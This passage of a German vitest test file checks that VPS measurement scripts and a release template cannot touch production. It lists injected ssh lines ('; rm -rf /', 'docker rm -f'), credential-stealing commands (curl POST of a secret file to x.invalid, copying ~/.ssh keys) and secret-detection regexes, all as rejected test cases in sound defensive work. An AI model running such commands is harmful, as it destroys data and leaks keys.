/* ==========================================================================
   VPS-MESSUNG (Vorbereitung, Betreiberentscheidung 15.12.2026 Nr. 2): Sicherheitsrahmen und Funktion der Skripte

   Der Nachweis wird auf dem VPS nur mit ausdrücklicher Freigabe ausgeführt (Freigabevorlage in der vertraulichen Ablage des Betreibers). Diese Prüfung
   hält fest, dass die Skripte dabei die Produktion nicht berühren können und dass sie ohne VPS funktionieren:
   - Messplan: gültig, deckt Abläufe, große Bestände, Widerrufbücher 10 000 bis 100 000 und Werkzeuge ab.
   - ablauf.sh (Trockenlauf, jeder Befehl im Wortlaut): nur vm-*-Container, Grenzen an jedem `docker run`, nur Netz „none“ bzw.
     das des Messservers, keine Mounts außerhalb des Messordners, keine Umgebung aus der Produktion, nur lesendes docker inspect
     mit festen Feldern an der Produktion, kein exec/cp/build/pull/network/volume.
   - Freigabevorlage: der Befehlswortlaut darin ist genau der des Trockenlaufs.
   - wache.sh: bricht bei jeder Schwelle ab, stoppt dann nur Messcontainer, fasst die Produktion nur lesend an.
   - ablauf.sh messen (mit nachgebildetem docker): Reihenfolge, Aufräumen, Weigerung ohne Wache oder nach Abbruch.
   - lokaler Trockenlauf (Saat, Server, Lastprofile) mit kleinen synthetischen Beständen.
   Aufruf: npx vitest run pruefungen/vps-messung.test.js
   ========================================================================== */
// zeit-ok: echte Kindprozesse (Wache, Ablaufskript) mit Wanduhr-Takt; Frische der Wache und Wartezeiten sind der Prüfgegenstand, keine Erwartung hängt an Datum oder Wochentag.
import { describe, it, expect, beforeAll, afterAll, vi } from "vitest";
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, lstatSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { SERVER_UMGEBUNG, SYNTHETISCH } from "../werkzeug/vps-messung/gemeinsam.mjs";
import { KIT_DATEIEN, kitBauen } from "../werkzeug/vps-messung/paket.mjs";
import { ABLAGE_LOKAL, BLOECKE, SSH_ALIAS, VPS_BASIS, abgleichen, basisGueltig, blockText, lokaleBeispiele, shaMarke, sshBeispiele, sshZeilePruefen, zeilePruefen } from "../werkzeug/vps-messung/vorlage-pruefen.mjs";
import { VARIANTE_STUFE1, schreibWurzeln, vorlageBauen, vorlageErzeugen, zielPruefen } from "../werkzeug/vps-messung/vorlage-erzeugen.mjs";

/* Zeitgrenze je Test: Viele Fälle starten dutzende Kindprozesse (ablauf.sh --trocken je Block, nachgebildetes docker, Wache). Ohne Last brauchen die
   langsamsten ohne eigene Grenze rund 2 bis 4 s; unter Konkurrenz um denselben Kern (nachgestellt mit einem Rechenprozess auf demselben Kern) stieg die
   Dauer auf 6 bis 8 s und riss die Standardgrenze von 5 s (Test „ssh-Zeilen (M3)“ und „R3“ rot, Ursache belegt). Die Grenze ist nur ein Schutz gegen
   Hängen; geprüft wird weiterhin dieselbe Aussage. Tests mit eigener Grenze behalten sie. */
vi.setConfig({ testTimeout: 60000 });

const wurzel = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const sk = path.join(wurzel, "werkzeug", "vps-messung");
const plan = JSON.parse(readFileSync(path.join(sk, "messplan.json"), "utf8")).messungen;
const BILD = "centric-vm:0123abcd";
/* Neutraler Vorgabewert von ablauf.sh ohne CENTRIC_VM_BASIS (der echte Messordner steht nicht im Repository). */
const BASIS_SOLL = "/opt/apps/centric-vm-beispiel";
const FREMD = "/opt/apps/centric-dienstplanung";
const A = SSH_ALIAS;
const HEIM = "/home/beispiel";   // Benutzerverzeichnis in Teststrings: kein echter Pfad
let tmp;
beforeAll(() => { tmp = mkdtempSync(path.join(os.tmpdir(), "vpsm-")); });
afterAll(() => { rmSync(tmp, { recursive: true, force: true }); });

const trocken = (...args) => {
  const r = spawnSync("bash", [path.join(sk, "ablauf.sh"), "--trocken", ...args], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BILD: BILD } });
  if (r.status !== 0) throw new Error(`ablauf.sh --trocken ${args.join(" ")}: ${r.status} ${r.stderr}`);
  return r.stdout;
};
/** Wörter einer Befehlszeile (einfache Anführungszeichen werden aufgelöst). */
const woerter = (zeile) => [...zeile.matchAll(/'([^']*)'|"([^"]*)"|(\S+)/g)].map((m) => m[1] ?? m[2] ?? m[3]);
const befehle = (text) => text.split("\n").filter((z) => z.startsWith("$ ")).map((z) => woerter(z.slice(2)));
const alleTrockenlaeufe = () => {
  const aus = [["vorpruefung"], ["anlegen"], ["probe"], ["wache-start"], ["wache-stop"], ["abbruch-quittieren"], ["aufraeumen"], ["abgeholt"], ["rueckbau"]];
  for (const m of plan) { aus.push(["saat", m.name]); aus.push([m.werkzeug ? "werkzeug" : "messen", m.name]); }
  return aus.map((a) => ({ a, text: trocken(...a) }));
};

describe("Messplan", () => {
  it("Namen eindeutig, Pflichtfelder, Zeitgrenzen, bekannte Profile", () => {
    const namen = plan.map((m) => m.name);
    expect(new Set(namen).size).toBe(namen.length);
    const profile = ["start", "ruhe", "lesen", "plan", "stempeln", "abschluss", "gemischt", "widerruf"];
    for (const m of plan) {
      expect(m.name).toMatch(/^[a-z][a-z0-9-]{2,60}$/);
      expect(["a", "b", "c", "d", "e"]).toContain(m.gruppe);
      expect(m.saat.personen).toBeGreaterThanOrEqual(12);
      expect(m.saat.monate).toBeGreaterThanOrEqual(1);
      expect(m.zeitgrenze).toBeGreaterThan(0);
      expect(m.zeitgrenze).toBeLessThanOrEqual(900);
      if (m.werkzeug) continue;
      for (const a of [m.last, ...(m.dann || [])]) expect(profile).toContain(a[a.indexOf("--profil") + 1]);
      for (const [k, v] of Object.entries(m.server || {})) { expect(k).toMatch(/^CENTRIC_[A-Z0-9_]+$/); expect(String(v)).toMatch(/^[A-Za-z0-9_.:-]+$/); expect(k).not.toMatch(/PASSWORT|TOKEN|SECRET|GEHEIM|SCHLUESSEL|KEY|PFEFFER|ADMIN|CODE/); }
    }
  });
  it("deckt Abläufe, große Bestände, Widerrufbücher 10 000 bis 100 000 und Werkzeuge ab", () => {
    const profile = new Set(plan.flatMap((m) => (m.werkzeug ? ["werkzeug"] : [m.last, ...(m.dann || [])].map((a) => a[a.indexOf("--profil") + 1]))));
    for (const p of ["start", "ruhe", "lesen", "plan", "stempeln", "abschluss", "gemischt", "widerruf", "werkzeug"]) expect(profile.has(p), p).toBe(true);
    expect(plan.filter((m) => m.saat.buch).map((m) => m.saat.buch).sort((a, b) => a - b)).toEqual([10000, 30000, 100000]);
    const aktionen = plan.filter((m) => m.last && m.last.includes("abschluss")).map((m) => m.last[m.last.indexOf("--aktion") + 1]);
    expect(aktionen).toEqual(expect.arrayContaining(["abschliessen", "wiederoeffnen", "korrektur-verwerfen"]));
    expect(Math.max(...plan.map((m) => m.saat.personen * m.saat.monate))).toBeLessThanOrEqual(400 * 36);
  });
});

describe("Messkit", () => {
  it("enthält genau die benannten Dateien samt gültiger Prüfsummen und keine Zugangsdaten", async () => {
    const ziel = path.join(tmp, "kit");
    const summen = await kitBauen(wurzel, ziel);
    expect(summen.length).toBe(KIT_DATEIEN.length);
    execFileSync("sha256sum", ["-c", "SHA256SUMS"], { cwd: ziel });
    const dateien = readdirSync(ziel, { recursive: true, withFileTypes: true }).filter((e) => e.isFile()).map((e) => path.relative(ziel, path.join(e.parentPath, e.name))).sort();
    expect(dateien).toEqual([...KIT_DATEIEN, "SHA256SUMS"].sort());
    for (const d of KIT_DATEIEN) {
      const inhalt = readFileSync(path.join(ziel, d), "utf8").split("\n").filter((z) => !/^\s*(#|\/\/|\*|\/\*)/.test(z)).join("\n").replace(/^.*!= \*centric-dienstplanung\*.*$/gm, "");   // die Schutzprüfung in ablauf.sh nennt den Ordner, um ihn abzulehnen
      expect(inhalt, d).not.toMatch(/BEGIN [A-Z ]*PRIVATE KEY|ghp_[A-Za-z0-9]{20}|AKIA[0-9A-Z]{16}/);
      expect(inhalt, d).not.toMatch(/centric-dienstplanung|(?<![\w])\.env\b/);
    }
  });
  it("lauf.mjs spricht nur loopback und lehnt andere Ziele und Profile ab", () => {
    const quelle = readFileSync(path.join(sk, "lauf.mjs"), "utf8");
    expect(quelle).not.toMatch(/https?\.request|fetch\(|node:net|node:dns|node:tls/);
    for (const args of [["--profil", "stempeln", "--ziel", "10.0.0.5:3000"], ["--profil", "stempeln", "--ziel", "centric-dienstplanung.de:443"], ["--profil", "unbekannt"], ["--profil", "stempeln", "--ziel", "127.0.0.1:3000x"]]) {
      const r = spawnSync("node", [path.join(sk, "lauf.mjs"), ...args], { encoding: "utf8" });
      expect(r.status, args.join(" ")).toBe(2);
    }
  });
});

describe("ablauf.sh: Sicherheitsrahmen im Wortlaut (Trockenlauf)", () => {
  const MESSNAMEN = ["vm-saat", "vm-server", "vm-last", "vm-werkzeug", "vm-probe"];
  const laeufe = alleTrockenlaeufe();
  const docker = laeufe.flatMap(({ text }) => befehle(text)).filter((w) => w[0] === "docker");

  it("führt im Trockenlauf nichts aus und nennt jeden Befehl", () => {
    expect(laeufe.length).toBeGreaterThan(30);
    for (const { text } of laeufe) expect(befehle(text).length).toBeGreaterThan(0);
  });
  /* Die Skripte der `bash -c`-Aufrufe sind fest; hier steht ihr Wortlaut, damit jede Änderung auffällt. */
  const BASH_SKRIPTE = new Set([
    "command -v flock jq sha256sum nice ionice setsid nohup >/dev/null",
    'cd "$1" && sha256sum -c SHA256SUMS',
    'setsid nohup nice -n 19 bash "$1/wache.sh" --basis "$2" --max-sekunden 10800 >/dev/null 2>&1 </dev/null &',
    'pid=$(cat "$1/wache.pid" 2>/dev/null || true); if [[ "$pid" =~ ^[0-9]+$ ]] && tr "\\0" " " < "/proc/$pid/cmdline" 2>/dev/null | grep -q wache.sh; then kill -TERM "$pid"; else echo "keine Wache"; fi',
    'CG=/sys/fs/cgroup/system.slice/docker-$("$1" inspect --format "{{.Id}}" vm-server).scope; { echo "== $3 $(date -u +%FT%TZ)"; for f in memory.peak memory.events cpu.stat; do echo "-- $f"; cat "$CG/$f" 2>&1 || true; done; } >> "$2"',
    '"$1" logs --tail 80 vm-server >> "$2" 2>&1 || true',
  ]);
  it("erlaubt nur bekannte Befehle; docker nur ps, inspect, stats, image, run, stop, rm; bash -c nur mit festen Skripten", () => {
    const erlaubt = new Set(["nproc", "free", "uptime", "df", "test", "bash", "install", "rm", "nice", "touch", "mv", "BEZUG_MS=$(date", "docker"]);
    for (const { text } of laeufe) for (const w of befehle(text)) expect(erlaubt.has(w[0]), w.join(" ")).toBe(true);
    for (const w of docker) expect(["ps", "inspect", "stats", "image", "run", "stop", "rm"], w.join(" ")).toContain(w[1]);
    for (const { text } of laeufe) for (const w of befehle(text).filter((x) => x[0] === "bash")) { expect(w[1], w.join(" ")).toBe("-c"); expect(BASH_SKRIPTE.has(w[2]), w[2]).toBe(true); }
    const alles = laeufe.map(({ text }) => text).join("\n");
    expect(alles).not.toMatch(/docker (exec|cp|commit|load|save|build|pull|restart|kill|update|network|volume|system|compose|login|push|tag|rename|attach)/);
    expect(alles).not.toMatch(/--privileged|--env-file|--volumes-from|--network host|--network bridge|--pid[ =]|--ipc|--userns|--device /);
    expect(alles).not.toMatch(/ -p |--publish|docker\.sock|centric-dienstplanung|\/\.env|\/data\/|zustand\.vor/);
    const skripte = [...BASH_SKRIPTE].join("\n");
    expect(skripte).not.toMatch(/centric-dp-web|docker (exec|rm|stop|run)|\.env|--env-file/);
  });
  it("liest die Produktion nur mit docker inspect --format, festen Feldern ohne Umgebung", () => {
    for (const w of docker.filter((x) => x.includes("centric-dp-web"))) {
      expect(w[1], w.join(" ")).toBe("inspect");
      const f = w[w.indexOf("--format") + 1];
      expect(f).toBeTruthy();
      expect(f).not.toMatch(/\.Config|\.Env|Mounts|Args|Path|Cmd|Labels|Binds/);
      expect(w[w.length - 1]).toBe("centric-dp-web");
    }
    const stats = docker.filter((w) => w[1] === "stats");
    expect(stats.length).toBeGreaterThan(0);
    for (const w of stats) expect(w).toContain("--no-stream");
  });
  it("stoppt und entfernt nur Messcontainer", () => {
    for (const w of docker.filter((x) => x[1] === "stop" || x[1] === "rm")) {
      const namen = w.slice(2).filter((a) => !a.startsWith("-") && !/^\d+$/.test(a));
      if (w[1] === "stop") expect(w.slice(2), "stop nur eines Messservers am Ende der Messung").toEqual(["-t", "20", "vm-server"]);
      expect(namen.length).toBeGreaterThan(0);
      for (const n of namen) expect(MESSNAMEN, w.join(" ")).toContain(n);
    }
    for (const w of docker.filter((x) => x[1] === "image")) { expect(["inspect", "rm"]).toContain(w[2]); expect(w[w.length - 1]).toBe(BILD); if (w[2] === "rm") expect(w[w.length - 1]).toMatch(/^centric-vm:/); }
    /* Ein Produktionsbild als Messbild wird beim Rückbau nie entfernt. */
    const r = spawnSync("bash", [path.join(sk, "ablauf.sh"), "--trocken", "rueckbau"], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BILD: "centric-dp:006029bd" } });
    expect(r.status).toBe(0);
    expect(r.stdout).not.toMatch(/image rm/);
    expect(r.stdout).toMatch(/bleibt/);
  });
  it("jedes docker run: Name vm-*, Grenzen, Netz none oder Messserver, Mounts nur im Messordner, Umgebung aus der Erlaubnisliste", () => {
    const runs = docker.filter((w) => w[1] === "run");
    expect(new Set(runs.map((w) => w[w.indexOf("--name") + 1]))).toEqual(new Set(MESSNAMEN.filter((n) => n !== "vm-probe").concat("vm-probe")));
    const erlaubtEnv = new Set(["NODE_ENV", "PORT", "CENTRIC_DATEN", "CENTRIC_ZUSTAND", "NODE_OPTIONS", ...Object.keys(SERVER_UMGEBUNG), ...plan.flatMap((m) => Object.keys(m.server || {}))]);
    for (const w of runs) {
      const wert = (opt) => w[w.indexOf(opt) + 1];
      const txt = w.join(" ");
      const name = wert("--name");
      expect(MESSNAMEN).toContain(name);
      for (const pflicht of ["--read-only", "--pull", "--cap-drop", "--security-opt", "--pids-limit", "--memory", "--memory-swap", "--cpus", "--cpuset-cpus", "--cpu-shares", "--device-read-bps", "--device-write-bps", "--label", "--restart", "--log-opt", "--tmpfs"])
        expect(w, `${name} ${pflicht}`).toContain(pflicht);
      expect(wert("--pull")).toBe("never");
      expect(wert("--cap-drop")).toBe("ALL");
      expect(wert("--security-opt")).toBe("no-new-privileges:true");
      expect(wert("--user")).toBe("1000:1000");
      expect(wert("--restart")).toBe("no");
      expect(wert("--label")).toBe("centric.vm-messung=1");
      expect(wert("--cpuset-cpus")).toBe("4,5");
      expect(wert("--cpu-shares")).toBe("2");
      expect(wert("--memory-swap")).toBe(wert("--memory"));
      expect(wert("--pids-limit")).toBe("256");
      expect(Number(wert("--cpus"))).toBeLessThanOrEqual(1.5);
      /* Werte im Wortlaut (M33–M35 u. a.): jede Änderung dieser Grenzen muss hier auffallen, auch ohne die vertrauliche Vorlage. */
      expect(wert("--device-write-bps")).toBe("/dev/vda:30mb");
      expect(wert("--device-read-bps")).toBe("/dev/vda:60mb");
      expect(w.flatMap((x, i) => (w[i - 1] === "--log-opt" ? [x] : []))).toEqual(["max-size=2m", "max-file=2"]);
      expect(wert("--log-driver")).toBe("json-file");
      expect(wert("--tmpfs")).toBe("/tmp:rw,noexec,nosuid,size=64m");
      expect(wert("--oom-score-adj")).toBe("500");
      expect(w).toContain("--no-healthcheck");
      expect(wert("--stop-timeout")).toBe("20");
      const t = w.indexOf("timeout");
      if (name !== "vm-probe") expect(w.slice(t, t + 5), `${name} timeout mit -k`).toEqual(["timeout", "-s", "TERM", "-k", "10"]);
      const mem = wert("--memory"); const mb = mem.endsWith("g") ? parseInt(mem, 10) * 1024 : parseInt(mem, 10);
      expect(mb, `${name} Speicher`).toBeLessThanOrEqual(name === "vm-saat" || name === "vm-probe" ? 1536 : 512);
      if (name === "vm-server") expect(mb).toBe(512);
      const netz = wert("--network");
      expect(name === "vm-last" ? netz === "container:vm-server" : netz === "none", `${name} Netz ${netz}`).toBe(true);
      const mounts = w.flatMap((x, i) => (w[i - 1] === "-v" ? [x] : []));
      for (const m of mounts) {
        const [quelle, ziel, art] = m.split(":");
        expect(quelle, txt).toMatch(new RegExp(`^${BASIS_SOLL}/(kit|saat|lauf|ergebnisse)(/(data|zustand|sicherungen))?$`));
        expect(ziel).toMatch(/^\/(mess|messdaten|ergebnisse|data|zustand|sicherungen)$/);
        if (quelle.endsWith("/kit")) expect(art).toBe("ro");
      }
      expect(w).not.toContain("-p"); // kollision-ok: w ist die Wortliste eines Befehls; toContain vergleicht ganze Elemente, keinen Teiltext
      for (const e of w.flatMap((x, i) => (w[i - 1] === "-e" ? [x] : []))) expect(erlaubtEnv.has(e.split("=")[0]), e).toBe(true);
      expect(w[w.indexOf(BILD) + 1]).toBe(name === "vm-probe" ? "sh" : "timeout");
      if (name === "vm-probe") expect([w[w.indexOf("sh") + 1], w[w.indexOf("sh") + 2].slice(0, 20)]).toEqual(["-c", "for f in memory.max "]);
      if (name === "vm-server") {
        expect(w).toContain("-d");
        const env = Object.fromEntries(w.flatMap((x, i) => (w[i - 1] === "-e" ? [x.split(/=(.*)/s).slice(0, 2)] : [])));
        for (const [k, v] of Object.entries(SERVER_UMGEBUNG)) expect(env[k], k).toBe(v);
        expect(env.CENTRIC_ADMIN).toBe(SYNTHETISCH.admin);
        expect(env.NODE_ENV).toBe("production");
      }
    }
  });
  it("Server und Last teilen sich höchstens zwei Kerne und 768 MiB (Rest bleibt der Produktion)", () => {
    const m = trocken("messen", "b3-stempeln-gross");
    const runs = befehle(m).filter((w) => w[0] === "docker" && w[1] === "run");
    const cpus = runs.reduce((s, w) => s + Number(w[w.indexOf("--cpus") + 1]), 0);
    const mem = runs.reduce((s, w) => s + parseInt(w[w.indexOf("--memory") + 1], 10), 0);
    expect(cpus).toBeLessThanOrEqual(2);
    expect(mem).toBeLessThanOrEqual(768);
  });
  it("CENTRIC_VM_OHNE_ZUSATZ lässt die Zusatzschalter des Messplans weg", () => {
    const mit = trocken("messen", "b3-stempeln-gross");
    expect(mit).toMatch(/-e CENTRIC_TEILSPEICHERUNG=true/);
    const ohne = spawnSync("bash", [path.join(sk, "ablauf.sh"), "--trocken", "messen", "b3-stempeln-gross"], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BILD: BILD, CENTRIC_VM_OHNE_ZUSATZ: "1" } });
    expect(ohne.status).toBe(0);
    expect(ohne.stdout).not.toMatch(/CENTRIC_TEILSPEICHERUNG/);
  });
  it("Umgebung des Messservers im Skript stimmt mit gemeinsam.mjs überein", () => {
    const text = readFileSync(path.join(sk, "ablauf.sh"), "utf8");
    const block = text.slice(text.indexOf("SERVER_ENV=("), text.indexOf("zusatz_env()"));
    for (const [k, v] of Object.entries(SERVER_UMGEBUNG)) expect(block, k).toContain(`-e ${k}=${v}`);
  });
  it("lehnt ungeeignete Messordner, Bilder und Namen ab", () => {
    const lauf = (env, ...a) => spawnSync("bash", [path.join(sk, "ablauf.sh"), "--trocken", ...a], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BILD: BILD, ...env } });
    expect(lauf({ CENTRIC_VM_BASIS: "/opt/apps/centric-dienstplanung" }, "anlegen").status).toBe(2);
    expect(lauf({ CENTRIC_VM_BASIS: `${BASIS_SOLL}/../centric-dienstplanung` }, "anlegen").status).toBe(2);
    expect(lauf({ CENTRIC_VM_BASIS: "/" }, "aufraeumen").status).toBe(2);
    expect(lauf({ CENTRIC_VM_BILD: "ghcr.io/x/y:latest" }, "probe").status).toBe(2);
    expect(lauf({ CENTRIC_VM_BILD: "" }, "probe").status).toBe(2);
    expect(lauf({}, "messen", "gibt-es-nicht").status).toBe(2);
    expect(lauf({}, "messen", "../x").status).toBe(2);
    expect(lauf({}, "messen", "e1-werkzeuge-gross").status).toBe(2);
    expect(lauf({}, "werkzeug", "b1-lesen-gross").status).toBe(2);
  });
});

describe("CENTRIC_VM_BASIS in vorlage-pruefen.mjs (Review A3): dieselbe Regel wie basis_pruefen in ablauf.sh", () => {
  const GUELTIG = ["/opt/apps/centric-vm-beispiel", "/opt/apps/centric-vm", "/tmp/centric-vm-test", "/home/abc/centric-vm-x", "/opt/apps/x/centric-vm-y"];
  const UNGUELTIG = ["/etc", "/", "/opt/apps", "/opt/apps/centric-dienstplanung", "/opt/apps/centric-vm-x/../centric-dienstplanung", "/opt/apps/../etc/centric-vm",
    "/opt/apps/centric-vm-x/centric-dienstplanung", "/var/centric-vm-x", "/opt/apps/centric-vm-x/", "/opt/apps/x", "opt/apps/centric-vm-x", "/opt/apps/centric-vm x",
    "/opt/apps/centric-vm-x;rm", "/opt/apps/centric-vm-x'", "/home/ABC/centric-vm-x", "~/centric-vm", ""];
  it("gültige Messordner werden angenommen, alles andere (auch /etc, .., centric-dienstplanung) abgelehnt", () => {
    for (const w of GUELTIG) expect(basisGueltig(w), w).toBe(true);
    for (const w of UNGUELTIG) expect(basisGueltig(w), JSON.stringify(w)).toBe(false);
    expect(basisGueltig(undefined)).toBe(false);
  });
  it("stimmt mit ablauf.sh überein: jeder Wert wird von beiden gleich beurteilt", () => {
    for (const w of [...GUELTIG, ...UNGUELTIG]) {
      if (w === "") continue;   // leer = nicht gesetzt (Vorgabe): kein Vergleichswert
      const r = spawnSync("bash", [path.join(sk, "ablauf.sh"), "--trocken", "anlegen"], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BILD: BILD, CENTRIC_VM_BASIS: w } });
      expect(r.status === 0, `${JSON.stringify(w)}: ablauf.sh ${r.status} ${r.stderr}`).toBe(basisGueltig(w));
    }
  });
  it("das Werkzeug bricht mit ungültigem CENTRIC_VM_BASIS beim Laden ab (kein Weiterarbeiten mit freien ssh-Zeilen)", () => {
    for (const w of ["/etc", "/opt/apps/centric-dienstplanung", "/opt/apps/centric-vm-x/../x"]) {
      const r = spawnSync(process.execPath, [path.join(sk, "vorlage-pruefen.mjs"), "--erzeugen"], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BASIS: w } });
      expect(r.status, w).not.toBe(0);
      expect(r.stderr, w).toMatch(/CENTRIC_VM_BASIS: ungültiger Wert/);
    }
    const ok = spawnSync(process.execPath, [path.join(sk, "vorlage-pruefen.mjs")], { encoding: "utf8", env: { PATH: process.env.PATH, CENTRIC_VM_BASIS: "/opt/apps/centric-vm-beispiel" } });
    expect(ok.status).toBe(2);   // ohne Argument: Aufrufhinweis, kein Ladefehler
  });
});

describe("Freigabevorlage", () => {
  const VORLAGE_VERTRAULICH = path.join(os.homedir(), ABLAGE_LOKAL.slice(2), "stabil", "vps-messung-vorlage.md");   // Ablage: CENTRIC_VM_ABLAGE (Vorgabe neutral)
  const grundgeruest = () => `${shaMarke()}\n${BLOECKE.map(blockText).join("\n")}\n\`\`\`\n${sshBeispiele().join("\n")}\n${lokaleBeispiele().join("\n")}\n\`\`\`\n`;
  it("der Abgleich erkennt unveränderten Wortlaut und jede Abweichung der Blöcke", () => {
    const text = grundgeruest();
    expect(abgleichen(text)).toEqual([]);
    expect(abgleichen(text.replace("--memory 512m", "--memory 4096m")).join("\n")).toMatch(/weicht vom Trockenlauf ab/);
    expect(abgleichen(text.replace("<!-- trocken: aufraeumen -->", "<!-- trocken: x -->")).join("\n")).toMatch(/Block fehlt: aufraeumen/);
  });
  it("der Abgleich prüft auch die ssh-Zeilen (M3): fremde Befehle, geänderte Namen, Bilder und Hüllen sind Fehler", () => {
    const text = grundgeruest();
    const ersetze = (von, nach) => { expect(text, von).toContain(von); return abgleichen(text.replace(von, nach)).join("\n"); };
    const z = sshBeispiele()[12];   // ablauf.sh anlegen
    for (const [von, nach] of [
      [z, `ssh ${A} 'docker system prune -af'`],
      [z, z.replace("anlegen", "anlegen; docker rm -f centric-dp-web")],
      [z, z.replace("bash $K/ablauf.sh anlegen", "docker rm -f centric-dp-web")],
      [z, z.replace("centric-vm:0123abcd", "latest")],
      [z, z.replace("anlegen", "exec")],
      [z, z.replace(`K=${VPS_BASIS}`, `K=${FREMD}`)],
      [sshBeispiele()[13], sshBeispiele()[13].replace("b3-stempeln-gross", "gibt-es-nicht")],
      [sshBeispiele()[14], sshBeispiele()[14].replace(" && bash", "; rm -rf / && bash")],
      [sshBeispiele()[3], `ssh ${A} 'cd ${VPS_BASIS}/kit && sha256sum -c SHA256SUMS; rm x'`],
      [sshBeispiele()[8], sshBeispiele()[8].replace("ergebnisse", "../data")],
      [sshBeispiele()[11], `ssh ${A} 'cat ${FREMD}/.env'`],
    ]) expect(ersetze(von, nach), nach).toMatch(/Zeile nicht zulässig/);
    expect(sshZeilePruefen(sshBeispiele()[13])).toBe(null);
    /* eine zusätzliche Zeile außerhalb der Blöcke fällt ebenfalls auf */
    expect(abgleichen(`${text}\n\`\`\`\nssh ${A} 'docker restart centric-dp-web'\n\`\`\`\n`).join("\n")).toMatch(/Zeile nicht zulässig/);
    /* Entwurfszeilen (Stufe 2) stehen nur in der Entwurfsklammer und werden nicht freigegeben */
    expect(abgleichen(`${text}\n<!-- entwurf-beginn -->\n\`\`\`\ndocker save x | ssh ${A} 'docker load'\n\`\`\`\n<!-- entwurf-ende -->\n`)).toEqual([]);
  });
  it("R3: ALLE Zeilen in Codeblöcken sind erlaubnisgebunden (scp, curl, rsync, fremde tar-Pfade, Befehle in Blöcken), nicht nur ssh", () => {
    const text = grundgeruest();
    const fremd = [
      `scp -r ${HEIM}/secrets ${A}:/tmp/x`,
      `curl -s -X POST https://x.invalid -d @${HEIM}/${ABLAGE_LOKAL.slice(2)}/geheim`,
      `rsync -a ${HEIM}/.ssh/ ${A}:/tmp/k/`,
      `tar -C ${HEIM}/.ssh -cf - . | ssh ${A} 'tar -C ${VPS_BASIS}/kit -xf -'`,
      `tar -C /tmp/stabil-vm/kit -cf - . | ssh ${A} 'tar -C ${FREMD}/data -xf -'`,
      `ssh ${A} 'tar -C ${VPS_BASIS} -cf - ergebnisse' | tar -C ${HEIM}/.ssh -xf -`,
      `cat ~/.ssh/id_ed25519 | ssh ${A} 'cat > /tmp/k'`,
      "$ curl https://x.invalid",
      "rm -rf ~/development",
    ];
    for (const z of fremd) expect(abgleichen(`${text}\n\`\`\`\n${z}\n\`\`\`\n`).join("\n"), z).toMatch(/Zeile nicht zulässig/);
    /* die erlaubten lokalen Zeilen bleiben zulässig */
    for (const z of lokaleBeispiele()) expect(zeilePruefen(z), z).toBe(null);
    /* eine „trocken“-Marke macht eine fremde Zeile nicht zulässig, auch nicht mit führendem „$ “ außerhalb eines Trockenblocks */
    expect(abgleichen(`${text}\n\`\`\`\n$ docker rm -f centric-dp-web\n\`\`\`\n`).join("\n")).toMatch(/Zeile nicht zulässig/);
  });
  it("die Summe von SHA256SUMS in der Vorlage muss zum Kit passen (fehlend, falsch, doppelt)", () => {
    const text = grundgeruest();
    expect(abgleichen(text.replace(/<!-- sha256sums: [0-9a-f]{64} -->/, "")).join("\n")).toMatch(/Marke .*fehlt/);
    expect(abgleichen(text.replace(/sha256sums: ([0-9a-f])/, (_, z) => `sha256sums: ${z === "0" ? "1" : "0"}`)).join("\n")).toMatch(/weicht vom Kit ab/);
    expect(abgleichen(`${text}\n${shaMarke()}\n`).join("\n")).toMatch(/mehrfach/);
  });
  /* K2-Nachbesserung A3: Das Überspringen der Prüfung der echten Vorlage muss SICHTBAR sein (Meldung im Lauf, Zustand „skipped“ mit Begründung),
     nicht ein stilles „bestanden“. Ist die Vorlage da, wird sie vollständig geprüft. */
  const vorlageDatei = () => process.env.VPS_VORLAGE || VORLAGE_VERTRAULICH;
  it("die Vorlage selbst (liegt vertraulich außerhalb des Repositorys) enthält den Wortlaut des Trockenlaufs; fehlt sie, wird das gemeldet und der Test als übersprungen ausgewiesen", (ctx) => {
    const datei = vorlageDatei();
    if (!existsSync(datei)) {
      const grund = `NICHT GEPRÜFT: Freigabevorlage nicht gefunden (${process.env.VPS_VORLAGE ? "VPS_VORLAGE" : "CENTRIC_VM_ABLAGE bzw. Vorgabe"}); vor jeder VPS-Messung CENTRIC_VM_SSH, CENTRIC_VM_BASIS und CENTRIC_VM_ABLAGE setzen, die Vorlage neu erzeugen und diesen Test mit gefundener Vorlage grün sehen`;
      console.warn(grund);
      ctx.skip(grund);
      return;
    }
    expect(abgleichen(readFileSync(datei, "utf8"))).toEqual([]);
  });
  it("der Vorlagenabgleich ist nicht abgeschaltet: eine veraltete Vorlage ist rot", () => {
    const alt = path.join(tmp, "veraltete-vorlage.md");
    writeFileSync(alt, `${shaMarke()}\n<!-- trocken: aufraeumen -->\n\`\`\`\nveraltet\n\`\`\`\n`);
    const meldungen = abgleichen(readFileSync(alt, "utf8"));
    expect(meldungen.length).toBeGreaterThan(0);
    expect(meldungen.join("\n")).toMatch(/weicht vom Trockenlauf ab|Block fehlt/);
  });
});

/* ------------------------------------------------------------------ Vorlage erzeugen (ein Aufruf nach jeder Kitänderung) */
describe("Vorlage erzeugen (vorlage-erzeugen.mjs)", () => {
  const BILD_REAL = "centric-dp:0123abcd";
  const DATUM = "2026-12-15";
  /** Neutrale Mustervorlage mit allen Platzhaltern; die Blöcke sind die des Abgleichs (BLOECKE). */
  const muster = () => [
    "# Muster", "<!-- sha256sums: @@SHA@@ -->", "",
    "Messplan (@@ANZAHL@@ Messungen, Summe @@ZEITSUMME@@ s)", "",
    "```", "node werkzeug/vps-messung/paket.mjs --ziel @@KIT@@", "mkdir -p @@ABLAGE@@/stabil/vps-messung/@@DATUM@@",
    "ssh @@SSH@@ 'ls @@BASIS@@/ergebnisse' ist Prosa im Codeblock nicht erlaubt", "```",
    "@@AB anlegen@@", "@@PAAR b3-stempeln-gross messen@@",
    ...BLOECKE.map((b) => `@@BLOCK ${b}@@`),
